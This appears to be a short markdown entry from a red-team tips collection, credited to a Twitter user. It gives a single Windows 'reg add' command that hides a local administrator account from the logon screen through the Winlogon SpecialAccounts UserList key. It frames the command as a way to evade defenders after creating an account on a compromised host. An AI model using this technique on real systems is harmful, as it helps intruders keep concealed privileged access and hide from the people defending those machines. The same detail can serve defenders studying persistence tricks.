---
name: "Hiding the local admin account"
url: ""
tagline: "@Alh4zr3d"
order: 3
added: 2023-01-11
---

```bash
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList" /t REG_DWORD /v alh4zr3d /d 0 /f
```

**Description:** *'Creating accounts is risky when evading blue, but when creating a local admin, use some cute sorcery in the registry to hide it.'*

**Credit:** [@Alh4zr3d](https://twitter.com/Alh4zr3d)

**Link:** [Twitter](https://twitter.com/Alh4zr3d/status/1612913838999113728)
